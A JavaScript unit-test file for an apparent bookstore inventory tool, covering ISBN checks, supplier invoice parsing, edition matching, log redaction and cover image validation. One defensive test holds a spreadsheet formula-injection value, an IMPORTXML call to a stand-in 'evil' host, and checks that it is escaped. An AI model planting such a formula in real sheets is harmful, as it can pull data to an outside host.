import { test } from "node:test";
import assert from "node:assert/strict";
import { normalizeIsbn, findIsbnsInText } from "../src/isbn.mjs";
import { parseCsv, linesFromRows, linesFromTextList, mapHeaders } from "../src/extract/tabular.mjs";
import { finalizeLine, receivedQuantity } from "../src/extract/lines.mjs";
import { checkDraft, copiesSource, isThinSynopsis } from "../src/describe.mjs";
import { safeCell } from "../src/google/sheets.mjs";
import { matchLine } from "../src/match.mjs";
import { mapGenres } from "../src/metadata/index.mjs";
import { authorsOverlap, parseMoneyToCents, titleKey } from "../src/text.mjs";
import { redact } from "../src/log.mjs";
import { inspectImage } from "../src/covers.mjs";
import sharp from "sharp";

test("ISBN: validates checksums, converts ISBN-10, keeps leading zeros, rejects SKUs", () => {
  assert.deepEqual(normalizeIsbn("978-1-668-03659-4"), { isbn13: "9781668036594", status: "valid" });
  assert.equal(normalizeIsbn("0064432771").isbn13, null); // bad check digit
  assert.equal(normalizeIsbn("0-06-443277-7").isbn13, "9780064432771"); // ISBN-10 with leading zero
  assert.equal(normalizeIsbn("9781668036595").status, "invalid"); // checksum off by one
  assert.equal(normalizeIsbn("BD-118274").status, "invalid"); // supplier SKU is never an ISBN
  assert.equal(normalizeIsbn("").status, "missing");
  assert.equal(normalizeIsbn("1234567890123").status, "invalid"); // 13 digits but not 978/979
  assert.deepEqual([...findIsbnsInText("Qty 2  ISBN 978-1-668-03659-4  $18.99; SKU 123456")], ["9781668036594"]);
});

test("CSV: maps supplier headers; cost is never treated as retail; shipped qty wins", () => {
  const rows = parseCsv('ISBN,Title,Author,Qty Ordered,Qty Shipped,Net Price,MSRP,Binding\n9781668036594,"The Lion Women of Tehran",Marjan Kamali,3,2,9.12,18.99,PB\n,Shipping,,,,7.50,,\n');
  const { lines } = linesFromRows(rows);
  assert.equal(lines.length, 2);
  const [book, ship] = lines;
  assert.equal(book.isbn13, "9781668036594");
  assert.equal(book.unitCostCents, 912);
  assert.equal(book.suggestedRetailCents, 1899);
  assert.equal(book.sellingPriceCents, null);
  assert.equal(book.format, "paperback");
  assert.equal(receivedQuantity(book), 2);
  assert.equal(ship.isBook, false);
});

test("Header 'Price' alone is supplier cost, not a selling price", () => {
  const m = mapHeaders(["ISBN", "Title", "Price", "Qty"]);
  assert.equal(m.unitCost, 2);
  assert.equal(m.sellingPrice, undefined);
});

test("Line status: cancelled/backordered lines add zero copies; order-only quantity is unknown", () => {
  assert.equal(receivedQuantity(finalizeLine({ title: "X", isbn: "9781668036594", qtyOrdered: 3, lineStatus: "Cancelled" })), 0);
  assert.equal(receivedQuantity(finalizeLine({ title: "X", isbn: "9781668036594", qtyOrdered: 3, qtyShipped: 0 })), 0);
  assert.equal(receivedQuantity(finalizeLine({ title: "X", isbn: "9781668036594", qtyOrdered: 3 })), null);
});

test("Text list: ISBN, quantity, explicit vs bare price, author", () => {
  const { lines } = linesFromTextList("9781668036594 The Lion Women of Tehran by Marjan Kamali x2 sell $18.99\nThe Seven Husbands of Evelyn Hugo - Taylor Jenkins Reid (1) $17.00");
  assert.equal(lines[0].isbn13, "9781668036594");
  assert.equal(lines[0].qtyReceived, 2);
  assert.equal(lines[0].sellingPriceCents, 1899);
  assert.equal(lines[0].author, "Marjan Kamali");
  assert.equal(lines[1].sellingPriceCents, null);
  assert.equal(lines[1].suggestedRetailCents, 1700);
  assert.equal(lines[1].isbnStatus, "missing");
});

test("Descriptions: rejects copied wording, hype, awards, formatting, and bad length", () => {
  const source = "In 1950s Tehran, seven-year-old Homa and Ellie become inseparable friends from opposite sides of the city.";
  assert.equal(copiesSource("Two girls in 1950s Tehran, seven-year-old Homa and Ellie become inseparable friends, grow up.", [source]), true);
  const ok = checkDraft("Two girls from very different neighborhoods of 1950s Tehran form a fierce friendship that carries them through ambition, politics, and a betrayal neither can forget. Decades later and an ocean away, a choice made in their youth comes back to test what loyalty is worth, in a novel about memory and the stories families tell to survive.", [source]);
  assert.deepEqual(ok.problems, []);
  assert.ok(checkDraft("A must-read masterpiece. " + "word ".repeat(40), [source]).problems.includes("uses claims or hype we don't allow"));
  assert.ok(checkDraft("Winner of a major award. " + "word ".repeat(40), [source]).problems.length > 0);
  assert.ok(checkDraft("Too short.", [source]).problems.includes("too short"));
  assert.ok(checkDraft("<b>Bold</b> " + "word ".repeat(40), [source]).problems.includes("contains formatting"));
  assert.equal(isThinSynopsis("A thriller by Lisa Jewell."), true);
});

test("Sheet safety: text that looks like a formula stays plain text", () => {
  assert.equal(safeCell('=IMPORTXML("http://evil","//a")'), `'=IMPORTXML("http://evil","//a")`);
  assert.equal(safeCell("+1 555"), "'+1 555");
  assert.equal(safeCell("Normal title"), "Normal title");
  assert.equal(safeCell(3), 3);
});

test("Matching: ISBN exact; same title different ISBN is a separate edition; similar titles need review", () => {
  const books = [
    { id: "b1", title: "The River Is Waiting", author: "Wally Lamb", isbn: "9781668006405", formats: [{ id: "paperback" }] },
    { id: "b2", title: "Flesh", author: "Author to be confirmed", isbn: "9781982122799", formats: [] },
    { id: "b3", title: "Midnight Library Notes", author: "Someone Else", formats: [] },
  ];
  assert.equal(matchLine({ isbn13: "9781668006405", title: "River Is Waiting" }, books).type, "existing-edition");
  const hc = matchLine({ isbn13: "9781668006399", title: "The River Is Waiting: A Novel", author: "Wally Lamb", format: "hardcover" }, books);
  assert.equal(hc.type, "other-edition");
  assert.equal(matchLine({ isbn13: "9781982122805", title: "Flesh", author: "David Szalay" }, books).type, "other-edition");
  assert.equal(matchLine({ isbn13: "9780000000002", title: "The Midnight Library", author: "Matt Haig" }, books).type, "new");
  assert.equal(matchLine({ isbn13: null, title: "The River Is Waiting", author: "Wally Lamb" }, books).type, "possible-match");
});

test("Text helpers", () => {
  assert.equal(titleKey("The River Is Waiting: A Novel (Oprah's Book Club)"), "river is waiting");
  assert.equal(authorsOverlap("Amal El-Mohtar, Max Gladstone", "Max Gladstone"), true);
  assert.equal(authorsOverlap("King, Stephen", "Stephen King"), true);
  assert.equal(parseMoneyToCents("$1,299.00"), 129900);
  assert.equal(parseMoneyToCents("free"), null);
  assert.deepEqual(mapGenres(["Juvenile Fiction", "Animals"]), ["Children's"]);
  assert.deepEqual(mapGenres(["Fiction", "Historical fiction", "Romance"]), ["Fiction", "Historical Fiction", "Romance"]);
});

test("Logs never contain keys, tokens, or emails", () => {
  assert.equal(redact("key sk-ant-abc123_XYZ and ghp_abcdefghijklmnopqrstuvwxyz12 mail a.b@c.com"), "key [redacted] and [redacted] mail [redacted]");
});

test("Cover checks: rejects tiny, placeholder, non-image; flags low resolution", async () => {
  const mk = (w, h, noise = true) => sharp({ create: { width: w, height: h, channels: 3, ...(noise ? { noise: { type: "gaussian", mean: 128, sigma: 50 } } : { background: "#ffffff" }) } }).jpeg().toBuffer();
  assert.equal((await inspectImage(await mk(120, 180))).ok, false);
  assert.equal((await inspectImage(await mk(600, 900, false))).reason, "blank placeholder image");
  assert.equal((await inspectImage(Buffer.from("<html>not found</html>".repeat(100)))).reason, "not an image");
  const low = await inspectImage(await mk(300, 450));
  assert.equal(low.ok, true);
  assert.equal(low.lowRes, true);
  assert.equal((await inspectImage(await mk(900, 300))).reason, "not book-shaped");
});
